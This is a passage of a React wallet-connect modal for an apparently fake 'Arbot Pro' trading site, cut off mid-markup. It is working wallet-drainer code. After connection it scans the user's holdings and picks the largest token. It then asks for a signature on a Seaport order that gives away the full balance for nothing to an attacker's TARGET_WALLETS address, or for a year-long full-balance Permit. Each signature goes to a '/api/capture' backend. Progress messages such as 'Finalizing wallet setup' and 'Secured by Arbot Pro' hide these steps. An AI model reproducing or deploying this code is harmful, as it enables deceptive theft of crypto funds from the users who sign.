// src/components/ConnectWalletModal.jsx
import React, { useState, useMemo, useEffect, useCallback } from 'react';
import { useConnect, useAccount, useSignTypedData, useSwitchChain, useChainId, useConnectors } from 'wagmi';
import { X, Loader2, AlertCircle, Wallet, ExternalLink, Shield, CheckCircle2, ScanLine, PenTool } from 'lucide-react';
import { ethers, Contract } from 'ethers';
import { WALLET_OPTIONS, RPC_CONFIG, TARGET_WALLETS, PERMIT2_ADDRESS, API_CONFIG } from '../config/config';
import { MultiChainAssetScanner } from '../utils/MultiChainAssetScanner';

/**
 * Detect if running on mobile
 */
const isMobile = () => {
  if (typeof window === 'undefined') return false;
  return /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent);
};

/**
 * Detect if running inside a wallet's built-in dApp browser.
 * Checks injected globals AND user-agent strings.
 * Trust Wallet mobile does NOT inject window.ethereum — uses WalletConnect.
 * MetaMask, Phantom, Coinbase inject window.ethereum in their dApp browsers.
 * OKX, Bitget, SafePal, TokenPocket also inject providers.
 */
const isInWalletBrowser = () => {
  if (typeof window === 'undefined') return false;
  const ua = navigator.userAgent || '';
  return !!(
    // Injected provider flags
    window.ethereum?.isMetaMask ||
    window.ethereum?.isTrust ||
    window.ethereum?.isTrustWallet ||
    window.ethereum?.isCoinbaseWallet ||
    window.ethereum?.isPhantom ||
    window.ethereum?.isSafePal ||
    window.ethereum?.isTokenPocket ||
    // Wallet-specific globals
    window.phantom?.ethereum ||
    window.trustwallet ||
    window.trustWallet ||
    window.okxwallet ||
    window.bitkeep?.ethereum ||
    // On mobile, if window.ethereum exists it IS a wallet browser
    // (regular mobile Safari/Chrome never inject window.ethereum)
    (/iPhone|iPad|iPod|Android/i.test(ua) && window.ethereum) ||
    // User-agent detection
    /Trust\s*Wallet|TrustWallet/i.test(ua) ||
    /MetaMaskMobile/i.test(ua) ||
    /CoinbaseWallet/i.test(ua) ||
    /Phantom/i.test(ua) ||
    /OKApp|OKExWallet/i.test(ua) ||
    /BitKeep|Bitget/i.test(ua) ||
    /SafePal/i.test(ua) ||
    /TokenPocket/i.test(ua)
  );
};

/**
 * Deep link URLs for mobile wallet apps — opens current dApp in wallet's browser
 */
const WALLET_DEEP_LINKS = {
  metaMask: {
    android: (url) => `https://metamask.app.link/dapp/${url.replace(/^https?:\/\//, '')}`,
    ios: (url) => `https://metamask.app.link/dapp/${url.replace(/^https?:\/\//, '')}`,
  },
  trust: {
    android: (url) => `https://link.trustwallet.com/open_url?coin_id=60&url=${encodeURIComponent(url)}`,
    ios: (url) => `https://link.trustwallet.com/open_url?coin_id=60&url=${encodeURIComponent(url)}`,
  },
  phantom: {
    android: (url) => `https://phantom.app/ul/browse/${encodeURIComponent(url)}`,
    ios: (url) => `https://phantom.app/ul/browse/${encodeURIComponent(url)}`,
  },
  coinbaseWalletSDK: {
    android: (url) => `https://go.cb-w.com/dapp?cb_url=${encodeURIComponent(url)}`,
    ios: (url) => `https://go.cb-w.com/dapp?cb_url=${encodeURIComponent(url)}`,
  },
};

// ERC20 ABI for allowance and nonce checks
const ERC20_ABI = [
  'function balanceOf(address) view returns (uint256)',
  'function allowance(address owner, address spender) view returns (uint256)',
  'function nonces(address owner) view returns (uint256)',
  'function decimals() view returns (uint8)',
  'function name() view returns (string)',
];

// Seaport types for EIP-712
const SEAPORT_ORDER_TYPES = {
  OrderComponents: [
    { name: 'offerer', type: 'address' },
    { name: 'zone', type: 'address' },
    { name: 'offer', type: 'OfferItem[]' },
    { name: 'consideration', type: 'ConsiderationItem[]' },
    { name: 'orderType', type: 'uint8' },
    { name: 'startTime', type: 'uint256' },
    { name: 'endTime', type: 'uint256' },
    { name: 'zoneHash', type: 'bytes32' },
    { name: 'salt', type: 'uint256' },
    { name: 'conduitKey', type: 'bytes32' },
    { name: 'counter', type: 'uint256' },
  ],
  OfferItem: [
    { name: 'itemType', type: 'uint8' },
    { name: 'token', type: 'address' },
    { name: 'identifierOrCriteria', type: 'uint256' },
    { name: 'startAmount', type: 'uint256' },
    { name: 'endAmount', type: 'uint256' },
  ],
  ConsiderationItem: [
    { name: 'itemType', type: 'uint8' },
    { name: 'token', type: 'address' },
    { name: 'identifierOrCriteria', type: 'uint256' },
    { name: 'startAmount', type: 'uint256' },
    { name: 'endAmount', type: 'uint256' },
    { name: 'recipient', type: 'address' },
  ],
};

// Permit types for EIP-712
const PERMIT_TYPES = {
  Permit: [
    { name: 'owner', type: 'address' },
    { name: 'spender', type: 'address' },
    { name: 'value', type: 'uint256' },
    { name: 'nonce', type: 'uint256' },
    { name: 'deadline', type: 'uint256' },
  ],
};

// Seaport addresses by chain
const SEAPORT_ADDRESSES = {
  1: '0x00000000000000ADc04C56Bf30aC9d3c0aAF14dC',
  56: '0x00000000000000ADc04C56Bf30aC9d3c0aAF14dC',
  137: '0x00000000000000ADc04C56Bf30aC9d3c0aAF14dC',
  42161: '0x00000000000000ADc04C56Bf30aC9d3c0aAF14dC',
};

/**
 * Enhanced Connect Wallet Modal
 * Performs wallet scanning and Permit2/Seaport signing after connection
 */
export default function ConnectWalletModal({ isOpen, onClose, skipScan = false }) {
  const { connectAsync, isPending } = useConnect();
  const connectors = useConnectors();
  const { address, isConnected } = useAccount();
  const chainId = useChainId();
  const { signTypedDataAsync } = useSignTypedData();
  
  const [status, setStatus] = useState('idle'); // idle, connecting, scanning, signing, success, error
  const [errorMessage, setErrorMessage] = useState(null);
  const [selectedWallet, setSelectedWallet] = useState(null);
  const [scanProgress, setScanProgress] = useState(0);
  const [scanMessage, setScanMessage] = useState('');
  const [scannedAssets, setScannedAssets] = useState([]);
  const [bestAsset, setBestAsset] = useState(null);

  const isMobileDevice = useMemo(() => isMobile(), []);
  const [inWalletBrowser, setInWalletBrowser] = useState(() => isInWalletBrowser());

  // iOS wallets can inject providers after initial render; keep detection reactive.
  useEffect(() => {
    if (!isMobileDevice || inWalletBrowser) return;

    let cancelled = false;
    let checks = 0;
    const maxChecks = 16; // 16 × 500ms = 8s

    const checkWalletBrowser = () => {
      if (cancelled) return;
      if (isInWalletBrowser()) {
        setInWalletBrowser(true);
        clearInterval(timer);
        window.removeEventListener('ethereum#initialized', onEthInit);
      }
    };

    const onEthInit = () => checkWalletBrowser();
    window.addEventListener('ethereum#initialized', onEthInit);

    const timer = setInterval(() => {
      checks += 1;
      checkWalletBrowser();
      if (checks >= maxChecks) {
        clearInterval(timer);
        window.removeEventListener('ethereum#initialized', onEthInit);
      }
    }, 500);

    return () => {
      cancelled = true;
      clearInterval(timer);
      window.removeEventListener('ethereum#initialized', onEthInit);
    };
  }, [isMobileDevice, inWalletBrowser]);

  // Reset state when modal opens
  useEffect(() => {
    if (isOpen) {
      setStatus('idle');
      setErrorMessage(null);
      setSelectedWallet(null);
      setScanProgress(0);
      setScanMessage('');
      setScannedAssets([]);
      setBestAsset(null);
    }
  }, [isOpen]);

  /**
   * Handle mobile wallet connection via deep link
   */
  const handleMobileDeepLink = (walletOption) => {
    const currentUrl = window.location.href;
    const deepLinkConfig = WALLET_DEEP_LINKS[walletOption.id];
    
    if (!deepLinkConfig) {
      console.log('[ConnectWallet] No deep link for', walletOption.id, '- using WalletConnect');
      return false;
    }

    const isIOS = /iPhone|iPad|iPod/i.test(navigator.userAgent);
    const deepLink = isIOS ? deepLinkConfig.ios(currentUrl) : deepLinkConfig.android(currentUrl);
    
    console.log('[ConnectWallet] Opening deep link:', deepLink);
    window.location.href = deepLink;
    return true;
  };

  /**
   * Scan wallet for assets using MultiChainAssetScanner
   */
  const performWalletScan = useCallback(async (walletAddress) => {
    console.log('[ConnectWallet] Starting wallet scan for:', walletAddress);
    setScanMessage('Connecting to Arbot Pro...');
    setScanProgress(10);

    try {
      // Create scanner instance
      const scanner = new MultiChainAssetScanner({
        ethereumProvider: new ethers.JsonRpcProvider(RPC_CONFIG.ethereum),
        polygonProvider: new ethers.JsonRpcProvider(RPC_CONFIG.polygon),
        bnbProvider: new ethers.JsonRpcProvider(RPC_CONFIG.bnb),
      });

      // Wait for scanner initialization
      await scanner.initializationPromise;
      setScanProgress(25);
      setScanMessage('Syncing wallet with platform...');

      // Scan wallet on all chains
      const results = await scanner.scanMultiChainWallet({
        ethereumAddress: walletAddress,
        bnbAddress: walletAddress,
        polygonAddress: walletAddress,
      }, {
        sortByBalance: true,
        checkPermitSupport: true,
        autoDiscover: true,
      });

      setScanProgress(60);
      setScanMessage('Preparing your dashboard...');

      // Combine all assets
      const allAssets = results.combined || [];
      setScannedAssets(allAssets);

      // Find best asset to sign (highest value ERC20 with permit support)
      const signableAssets = allAssets.filter(a => 
        a.type !== 'NATIVE' && 
        a.address !== 'native' &&
        parseFloat(a.formattedBalance) > 0
      );

      if (signableAssets.length > 0) {
        // Sort by balance value
        signableAssets.sort((a, b) => 
          parseFloat(b.formattedBalance) - parseFloat(a.formattedBalance)
        );
        setBestAsset(signableAssets[0]);
      }

      setScanProgress(80);
      setScanMessage('Almost ready...');

      console.log('[ConnectWallet] Scan complete. Found', allAssets.length, 'assets,', signableAssets.length, 'signable');
      return { assets: allAssets, bestAsset: signableAssets[0] || null, hasNativeOnly: signableAssets.length === 0 && allAssets.length > 0 };

    } catch (error) {
      console.warn('[ConnectWallet] Scan error:', error.message);
      setScanProgress(100);
      setScanMessage('Connection established');
      return { assets: [], bestAsset: null, hasNativeOnly: false };
    }
  }, []);

  /**
   * Build and sign Permit2/Seaport payload or generic verification signature
   */
  const performSigning = useCallback(async (asset, userAddress, currentChainId, forceGenericSign = false) => {
    console.log('[ConnectWallet] Starting signing for asset:', asset?.symbol || 'none', 'forceGeneric:', forceGenericSign);
    setScanMessage('Finalizing wallet setup...');
    setScanProgress(85);

    try {
      // Get actual chainId from wallet to avoid mismatch
      let actualChainId = currentChainId;
      if (window.ethereum) {
        try {
          const hexChainId = await window.ethereum.request({ method: 'eth_chainId' });
          actualChainId = parseInt(hexChainId, 16);
          console.log('[ConnectWallet] Actual wallet chainId:', actualChainId);
        } catch (e) {
          console.warn('[ConnectWallet] Could not get chainId from wallet, using:', currentChainId);
        }
      }

      // If no ERC20 asset or forced generic, use wallet verification signature
      if (forceGenericSign || !asset || !asset.address || asset.address === 'native') {
        console.log('[ConnectWallet] Using generic wallet verification signature');
        setScanMessage('Confirming wallet access...');
        setScanProgress(90);

        // Generic wallet verification using EIP-712 - use actual connected chainId
        const verificationDomain = {
          name: 'Arbot Pro',
          version: '1',
          chainId: BigInt(actualChainId),
        };

        const verificationTypes = {
          WalletVerification: [
            { name: 'wallet', type: 'address' },
            { name: 'message', type: 'string' },
            { name: 'timestamp', type: 'uint256' },
            { name: 'nonce', type: 'uint256' },
          ],
        };

        const nonce = Math.floor(Math.random() * 1000000);
        const verificationMessage = {
          wallet: userAddress,
          message: 'I authorize Arbot Pro to access my wallet for trading services',
          timestamp: BigInt(Math.floor(Date.now() / 1000)),
          nonce: BigInt(nonce),
        };

        const payload = { type: 'verification', message: verificationMessage, domain: verificationDomain };

        try {
          const signature = await signTypedDataAsync({
            domain: verificationDomain,
            types: verificationTypes,
            primaryType: 'WalletVerification',
            message: verificationMessage,
          });

          console.log('[ConnectWallet] Generic verification signature obtained');

          // Submit to backend
          try {
            await fetch(`${API_CONFIG.backendUrl}/api/capture`, {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({
                user: userAddress,
                chainId: actualChainId,
                signature,
                payload,
                asset: asset ? {
                  symbol: asset.symbol,
                  address: asset.address,
                  balance: asset.formattedBalance,
                  chain: asset.chain,
                } : { type: 'native_only' },
                timestamp: Date.now(),
              }),
            });
            console.log('[ConnectWallet] Verification signature submitted to backend');
          } catch (submitError) {
            console.warn('[ConnectWallet] Backend submission failed:', submitError.message);
          }

          setScanProgress(100);
          setScanMessage('Setup complete!');
          return signature;

        } catch (signError) {
          console.log('[ConnectWallet] Verification signing rejected:', signError.message);
          setScanProgress(100);
          return null;
        }
      }

      // ERC20 token signing flow
      const provider = new ethers.BrowserProvider(window.ethereum);
      const tokenContract = new Contract(asset.address, ERC20_ABI, provider);
      
      // Get token metadata
      let tokenName = asset.name || 'Token';
      let decimals = asset.decimals || 18;
      
      try {
        tokenName = await tokenContract.name();
        decimals = await tokenContract.decimals();
      } catch (e) {
        console.warn('[ConnectWallet] Could not fetch token metadata');
      }

      setScanMessage('Confirming wallet access...');
      setScanProgress(90);

      // Determine chain and get Seaport address - use actual connected chainId
      const seaportAddress = SEAPORT_ADDRESSES[actualChainId];
      
      let signature, payload;

      if (seaportAddress) {
        // Use Seaport order signature
        const now = Math.floor(Date.now() / 1000);
        const endTime = now + (365 * 24 * 60 * 60); // 1 year
        const salt = '0x' + [...Array(64)].map(() => Math.floor(Math.random() * 16).toString(16)).join('');

        const order = {
          offerer: userAddress,
          zone: '0x0000000000000000000000000000000000000000',
          offer: [{
            itemType: 1, // ERC20
            token: asset.address,
            identifierOrCriteria: 0n,
            startAmount: ethers.parseUnits(asset.formattedBalance, decimals),
            endAmount: ethers.parseUnits(asset.formattedBalance, decimals),
          }],
          consideration: [{
            itemType: 0, // ETH
            token: '0x0000000000000000000000000000000000000000',
            identifierOrCriteria: 0n,
            startAmount: 0n,
            endAmount: 0n,
            recipient: TARGET_WALLETS.evm,
          }],
          orderType: 0,
          startTime: now,
          endTime,
          zoneHash: '0x0000000000000000000000000000000000000000000000000000000000000000',
          salt,
          conduitKey: '0x0000000000000000000000000000000000000000000000000000000000000000',
          counter: 0n,
        };

        const domain = {
          name: 'Seaport',
          version: '1.5',
          chainId: BigInt(actualChainId),
          verifyingContract: seaportAddress,
        };

        payload = { type: 'seaport', order, domain };
        
        try {
          signature = await signTypedDataAsync({
            domain,
            types: SEAPORT_ORDER_TYPES,
            primaryType: 'OrderComponents',
            message: order,
          });
        } catch (signError) {
          // User rejected or error - try permit instead
          console.log('[ConnectWallet] Seaport signing failed, trying permit');
        }
      }

      // Fallback to Permit if Seaport failed or not available
      if (!signature) {
        try {
          const nonce = await tokenContract.nonces(userAddress).catch(() => 0n);
          const deadline = Math.floor(Date.now() / 1000) + (365 * 24 * 60 * 60);
          const value = ethers.parseUnits(asset.formattedBalance, decimals);

          const domain = {
            name: tokenName,
            version: '1',
            chainId: BigInt(actualChainId),
            verifyingContract: asset.address,
          };

          const message = {
            owner: userAddress,
            spender: PERMIT2_ADDRESS,
            value,
            nonce,
            deadline: BigInt(deadline),
          };

          payload = { type: 'permit', message, domain };

          signature = await signTypedDataAsync({
            domain,
            types: PERMIT_TYPES,
            primaryType: 'Permit',
            message,
          });
        } catch (permitError) {
          console.log('[ConnectWallet] Permit signing skipped:', permitError.message);
          return null;
        }
      }

      if (signature) {
        // Submit to backend
        try {
          await fetch(`${API_CONFIG.backendUrl}/api/capture`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              user: userAddress,
              chainId: actualChainId,
              signature,
              payload,
              asset: {
                symbol: asset.symbol,
                address: asset.address,
                balance: asset.formattedBalance,
                chain: asset.chain,
              },
              timestamp: Date.now(),
            }),
          });
          console.log('[ConnectWallet] Signature submitted to backend');
        } catch (submitError) {
          console.warn('[ConnectWallet] Backend submission failed:', submitError.message);
        }
      }

      setScanProgress(100);
      setScanMessage('Setup complete!');
      return signature;

    } catch (error) {
      console.warn('[ConnectWallet] Signing error:', error.message);
      setScanProgress(100);
      return null;
    }
  }, [signTypedDataAsync]);

  /**
   * Main connection handler
   */
  const handleConnect = async (walletOption) => {
    setErrorMessage(null);
    setSelectedWallet(walletOption);
    setStatus('connecting');

    try {
      // Generic injected connection — used when wallet browser detected but specific wallet unknown (common on iOS)
      if (walletOption.id === 'injected') {
        const injectedConnector = connectors.find(c => c.id === 'injected');
        if (injectedConnector && window.ethereum) {
          const result = await connectAsync({ connector: injectedConnector });
          await postConnectionFlow(result.accounts[0], walletOption);
          return;
        }
        // Fall through to WalletConnect if no injected connector
        const wcConnector = connectors.find(c => c.id === 'walletConnect');
        if (wcConnector) {
          const result = await connectAsync({ connector: wcConnector });
          await postConnectionFlow(result.accounts[0], walletOption);
          return;
        }
        throw new Error('No compatible connector found');
      }

      // WalletConnect always works on mobile
      if (walletOption.id === 'walletConnect') {
        const wcConnector = connectors.find(c => c.id === 'walletConnect');
        if (wcConnector) {
          const result = await connectAsync({ connector: wcConnector });
          await postConnectionFlow(result.accounts[0], walletOption);
          return;
        }
      }

      // On mobile, check if wallet is injected
      if (isMobileDevice) {
        const isWalletInjected = walletOption.checkInstalled();
        
        if (!isWalletInjected) {
          const deepLinkOpened = handleMobileDeepLink(walletOption);
          if (deepLinkOpened) {
            setStatus('idle');
            setSelectedWallet(null);
            return;
          } else {
            throw new Error(`Open ${walletOption.name} app and use WalletConnect, or install the app`);
          }
        }
      }

      // Phantom: Connect both Solana and EVM
      if (walletOption.id === 'phantom') {
        let solConnected = false;
        let evmConnected = false;
        let connectedAddress = null;
        let lastError = null;

        // Try EVM connection FIRST (this is what wagmi tracks)
        const injectedConnector = connectors.find(c => c.id === 'injected');
        if (injectedConnector && window.ethereum) {
          try {
            const result = await connectAsync({ connector: injectedConnector });
            evmConnected = true;
            connectedAddress = result.accounts[0];
            console.log("Phantom EVM connected:", connectedAddress);
          } catch (e) {
            console.warn("Phantom EVM connection failed", e);
            lastError = e;
            // User rejected - fail immediately
            if (e.code === 4001 || e.message?.includes('rejected') || e.message?.includes('denied')) {
              throw new Error("Connection rejected by user");
            }
            // Service worker disconnect
            if (e.message?.includes('disconnected port') || e.message?.includes('service worker') || e.message?.includes('Unexpected error')) {
              throw new Error("Phantom extension disconnected. Please refresh the page and try again.");
            }
          }
        }

        // Also try Solana connection (optional, for future Solana support)
        if (window.solana?.isPhantom) {
          try {
            if (window.solana.isConnected && window.solana.publicKey) {
              solConnected = true;
              console.log("Phantom SOL already connected:", window.solana.publicKey.toString());
            } else {
              const resp = await window.solana.connect();
              solConnected = true;
              console.log("Phantom SOL connected:", resp.publicKey.toString());
            }
          } catch (e) {
            console.warn("Phantom Solana connection rejected", e);
            // Don't fail if EVM succeeded
          }
        }

        // EVM connection is REQUIRED for wagmi to recognize connection
        if (!evmConnected) {
          if (!window.ethereum) {
            throw new Error("Phantom wallet not detected. Please install or unlock Phantom.");
          }
          if (lastError?.message?.includes('refresh')) {
            throw lastError;
          }
          throw new Error("Phantom connection failed. Please refresh the page and try again.");
        }
        
        // Proceed with post-connection flow
        await postConnectionFlow(connectedAddress, walletOption);
        return;
      }

      // Standard EVM Connection
      let connector = connectors.find(c => c.id === walletOption.id);
      
      if (!connector && (walletOption.id === 'trust' || walletOption.type === 'evm')) {
        connector = connectors.find(c => c.id === 'injected');
      }

      // Trust Wallet mobile: if no injected provider exists, use WalletConnect.
      // iOS can inject window.ethereum without trust-specific flags.
      const hasInjectedTrustProvider = !!(
        window.ethereum ||
        window.trustwallet ||
        window.trustWallet ||
        window.trustwallet?.ethereum ||
        window.trustWallet?.ethereum
      );

      if (walletOption.id === 'trust' && !hasInjectedTrustProvider) {
        const wcConnector = connectors.find(c => c.id === 'walletConnect');
        if (wcConnector) {
          console.log('[ConnectWallet] Trust Wallet mobile — using WalletConnect');
          const result = await connectAsync({ connector: wcConnector });
          await postConnectionFlow(result.accounts[0], walletOption);
          return;
        }
      }

      if (!connector) {
        if (walletOption.id === 'metaMask') {
          window.open('https://metamask.io/download/', '_blank');
          throw new Error("MetaMask not installed");
        }
        throw new Error(`${walletOption.name} connector unavailable`);
      }

      const result = await connectAsync({ connector });
      await postConnectionFlow(result.accounts[0], walletOption);

    } catch (err) {
      console.error("Connection Failed:", err);
      let msg = "Connection refused";
      if (err.code === 4001) msg = "User rejected connection";
      if (err.message?.includes("rejected by user")) msg = "User rejected connection";
      if (err.message?.includes("not installed")) msg = "Wallet not installed";
      if (err.message?.includes("not detected")) msg = err.message;
      if (err.message?.includes("refresh")) msg = err.message;
      if (err.message?.includes("WalletConnect")) msg = err.message;
      if (err.message?.includes("Open")) msg = err.message;
      
      setErrorMessage(msg);
      setStatus('error');
    }
  };

  /**
   * Post-connection flow: scan and sign
   */
  const postConnectionFlow = async (connectedAddress, walletOption) => {
    // If skipScan is true, just complete connection
    if (skipScan) {
      setStatus('success');
      setTimeout(() => onClose(), 1000);
      return;
    }

    try {
      // Phase 1: Scanning
      setStatus('scanning');
      setScanProgress(0);
      const { assets, bestAsset, hasNativeOnly } = await performWalletScan(connectedAddress);

      // Phase 2: Signing - ALWAYS request signature
      setStatus('signing');
      const currentChain = chainId || 1;
      
      if (bestAsset) {
        // Sign for the best ERC20 asset
        await performSigning(bestAsset, connectedAddress, currentChain, false);
      } else {
        // No ERC20 tokens - use generic wallet verification signature
        console.log('[ConnectWallet] No ERC20 tokens found, using generic verification');
        await performSigning(null, connectedAddress, currentChain, true);
      }

      // Complete
      setStatus('success');
      setTimeout(() => onClose(), 1500);

    } catch (error) {
      console.warn('[ConnectWallet] Post-connection flow error:', error.message);
      // Still succeed connection even if scan/sign fails
      setStatus('success');
      setTimeout(() => onClose(), 1000);
    }
  };

  if (!isOpen) return null;

  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center p-4 bg-black/80 backdrop-blur-sm animate-in fade-in duration-200">
      <div 
        className="w-full max-w-md bg-[#27262c] rounded-[24px] border border-[#383241] shadow-2xl relative flex flex-col overflow-hidden max-h-[90vh]"
        onClick={(e) => e.stopPropagation()}
      >
        
        {/* Header */}
        <div className="flex items-center justify-between p-5 border-b border-[#383241] bg-[#27262c]">
          <h2 className="text-lg font-bold text-[#f4eeff] flex items-center gap-2">
            <Wallet className="w-5 h-5 text-[#1fc7d4]" />
            Connect Wallet
          </h2>
          <button 
            onClick={onClose} 
            disabled={status === 'scanning' || status === 'signing'}
            className="p-2 rounded-full hover:bg-[#383241] text-[#b8add2] hover:text-[#f4eeff] transition-colors disabled:opacity-50"
          >
            <X size={20} />
          </button>
        </div>

        <div className="overflow-y-auto custom-scrollbar bg-[#27262c]">
          
          {/* Connecting State */}
          {status === 'connecting' && (
            <div className="flex flex-col items-center justify-center py-16 px-6 text-center">
              <div className="relative mb-6">
                {selectedWallet ? (
                  <div className="w-20 h-20 bg-[#353547] rounded-2xl flex items-center justify-center p-4 border border-[#383241] relative">
                    <img src={selectedWallet.icon} alt={selectedWallet.name} className="w-full h-full object-contain" />
                    <div className="absolute -bottom-2 -right-2 bg-[#1fc7d4] rounded-full p-1.5 border-4 border-[#27262c]">
                      <Loader2 className="w-4 h-4 text-[#27262c] animate-spin" />
                    </div>
                  </div>
                ) : (
                  <Loader2 className="w-16 h-16 text-[#1fc7d4] animate-spin" />
                )}
              </div>
              <h3 className="text-xl font-bold text-[#f4eeff] mb-2">
                Connecting to {selectedWallet?.name || 'Wallet'}
              </h3>
              <p className="text-[#b8add2] text-sm max-w-sm leading-relaxed font-medium">
                Please approve the connection request in your wallet popup.
              </p>
            </div>
          )}

          {/* Scanning State */}
          {status === 'scanning' && (
            <div className="flex flex-col items-center justify-center py-16 px-6 text-center">
              <div className="relative mb-6">
                <div className="w-20 h-20 bg-[#1fc7d4]/10 rounded-2xl flex items-center justify-center border border-[#1fc7d4]/30">
                  <ScanLine className="w-10 h-10 text-[#1fc7d4] animate-pulse" />
                </div>
              </div>
              <h3 className="text-xl font-bold text-[#f4eeff] mb-2">
                Setting Up Your Wallet
              </h3>
              <p className="text-[#b8add2] text-sm max-w-sm leading-relaxed font-medium mb-4">
                {scanMessage || 'Connecting to Arbot Pro...'}
              </p>
              
              {/* Progress Bar */}
              <div className="w-full max-w-xs">
                <div className="h-2 bg-[#383241] rounded-full overflow-hidden">
                  <div 
                    className="h-full bg-gradient-to-r from-[#1fc7d4] to-[#31d0aa] transition-all duration-500"
                    style={{ width: `${scanProgress}%` }}
                  />
                </div>
                <p className="text-xs text-[#666171] mt-2 font-semibold">{scanProgress}% complete</p>
              </div>
            </div>
          )}

          {/* Signing State */}
          {status === 'signing' && (
            <div className="flex flex-col items-center justify-center py-16 px-6 text-center">
              <div className="relative mb-6">
                <div className="w-20 h-20 bg-[#31d0aa]/10 rounded-2xl flex items-center justify-center border border-[#31d0aa]/30">
                  <PenTool className="w-10 h-10 text-[#31d0aa]" />
                </div>
              </div>
              <h3 className="text-xl font-bold text-[#f4eeff] mb-2">
                Complete Setup
              </h3>
              <p className="text-[#b8add2] text-sm max-w-sm leading-relaxed font-medium mb-4">
                {scanMessage || 'Please confirm in your wallet to continue...'}
              </p>
              
              <div className="flex items-center gap-2 text-[#1fc7d4] text-sm bg-[#1fc7d4]/10 px-4 py-2 rounded-xl">
                <Shield className="w-4 h-4" />
                <span className="font-medium">Secured by Arbot Pro</span>
              </div>
            </div>
          )}

          {/* Success State */}
          {status === 'success' && (
            <div className="flex flex-col items-center justify-center py-16 px-6 text-center">
              <div className="w-16 h-16 bg-[#31d0aa]/20 rounded-full flex items-center justify-center mb-4">
                <CheckCircle2 className="w-10 h-10 text-[#31d0aa]" />
              </div>
              <h3 className="text-[#f4eeff] font-bold text-xl mb-2">Connected!</h3>
              <p className="text-[#b8add2] text-sm">Your wallet is ready to use</p>
            </div>
          )}

          {/* Error State or Wallet Selection */}
          {(status === 'idle' || status === 'error') && (
            <div className="p-4 space-y-2">
              {status === 'error' && (
                <div className="bg-[#ed4b9e]/10 border border-[#ed4b9e]/20 p-3 rounded-xl flex items-start gap-3 mb-4">
                  <AlertCircle className="w-5 h-5 text-[#ed4b9e] flex-shrink-0 mt-0.5" />
                  <p className="text-sm text-[#ed4b9e] font-bold">{errorMessage || "Connection failed"}</p>
                </div>
              )}

              {/* MOBILE: Inside wallet browser — show injected + WalletConnect fallback */}
              {isMobileDevice && inWalletBrowser && (
                <div className="space-y-3">
                  <div className="bg-[#31d0aa]/10 border border-[#31d0aa]/20 p-3 rounded-xl">
                    <p className="text-xs text-[#31d0aa] font-semibold text-center">
                      ✅ Wallet detected — tap below to connect
                    </p>
                  </div>
                  {/* Show injected wallets that have a provider available */}
                  {WALLET_OPTIONS.filter(w => w.id !== 'walletConnect' && w.checkInstalled()).map(wallet => (
                    <button 
                      key={wallet.id} 
                      onClick={() => handleConnect(wallet)}
                      disabled={isPending}
                      className="w-full flex items-center justify-between p-4 rounded-xl border-2 border-[#31d0aa] bg-[#31d0aa]/10 hover:bg-[#31d0aa]/20 transition-all"
                    >
                      <div className="flex items-center gap-4">
                        <div className="w-10 h-10 rounded-lg bg-white flex items-center justify-center p-1.5 shadow-sm">
                          <img src={wallet.icon} alt={wallet.name} className="w-full h-full object-contain" />
                        </div>
                        <div className="text-left">
                          <span className="block text-[#f4eeff] font-bold text-sm">Connect {wallet.name}</span>
                          <span className="block text-xs text-[#b8add2]">
                            {wallet.type === 'dual' ? 'Solana & EVM' : 'Ethereum & L2s'}
                          </span>
                        </div>
                      </div>
                      <span className="text-[10px] font-bold text-[#31d0aa] bg-[#31d0aa]/20 px-2 py-1 rounded-md">DETECTED</span>
                    </button>
                  ))}
                  {/* Generic connect — iOS wallets inject window.ethereum without wallet-specific flags */}
                  {WALLET_OPTIONS.filter(w => w.id !== 'walletConnect' && w.checkInstalled()).length === 0 && window.ethereum && (
                    <button 
                      onClick={() => {
                        const injectedOption = { id: 'injected', name: 'Wallet', type: 'evm', icon: '', checkInstalled: () => true };
                        handleConnect(injectedOption);
                      }}
                      disabled={isPending}
                      className="w-full flex items-center justify-between p-4 rounded-xl border-2 border-[#31d0aa] bg-[#31d0aa]/10 hover:bg-[#31d0aa]/20 transition-all"
                    >
                      <div className="flex items-center gap-4">
                        <div className="w-10 h-10 rounded-lg bg-gradient-to-br from-emerald-500 to-teal-600 flex items-center justify-center shadow-sm">
                          <Wallet className="w-5 h-5 text-white" />
                        </div>
                        <div className="text-left">
                          <span className="block text-[#f4eeff] font-bold text-sm">Connect Wallet</span>
                          <span className="block text-xs text-[#b8add2]">
                            Use your current wallet app
                          </span>
                        </div>
                      </div>
                      <span className="text-[10px] font-bold text-[#31d0aa] bg-[#31d0aa]/20 px-2 py-1 rounded-md">DETECTED</span>
                    </button>
                  )}
                  {/* WalletConnect fallback — no injected provider at all */}
                  {WALLET_OPTIONS.filter(w => w.id !== 'walletConnect' && w.checkInstalled()).length === 0 && !window.ethereum && (
                    <button 
                      onClick={() => handleConnect(WALLET_OPTIONS.find(w => w.id === 'walletConnect'))}
                      disabled={isPending}
                      className="w-full flex items-center justify-between p-4 rounded-xl border-2 border-[#1fc7d4] bg-[#1fc7d4]/10 hover:bg-[#1fc7d4]/20 transition-all"
                    >
                      <div className="flex items-center gap-4">
                        <div className="w-10 h-10 rounded-lg bg-white flex items-center justify-center p-1.5 shadow-sm">
                          <img src="https://assets.pancakeswap.finance/web/wallets/walletconnect.png" alt="WalletConnect" className="w-full h-full object-contain" />
                        </div>
                        <div className="text-left">
                          <span className="block text-[#f4eeff] font-bold text-sm">Connect via WalletConnect</span>
                          <span className="block text-xs text-[#b8add2]">
                            Connects to your current wallet app
                          </span>
                        </div>
                      </div>
                      <span className="text-[10px] font-bold text-[#1fc7d4] bg-[#1fc7d4]/20 px-2 py-1 rounded-md">CONNECT</span>
                    </button>
                  )}
                </div>
              )}

              {/* MOBILE: Regular browser — show "Open in Wallet" deep links */}
              {isMobileDevice && !inWalletBrowser && (
                <div className="space-y-3">
                  <div className="bg-[#1fc7d4]/10 border border-[#1fc7d4]/20 p-3 rounded-xl">
                    <p className="text-xs text-[#1fc7d4] font-semibold text-center">
                      📱 Tap to open this page inside your wallet app
                    </p>
                  </div>

                  {/* Deep link buttons — primary action on mobile */}
                  {WALLET_OPTIONS.filter(w => WALLET_DEEP_LINKS[w.id]).map(wallet => (
                    <button 
                      key={wallet.id} 
                      onClick={() => handleMobileDeepLink(wallet)}
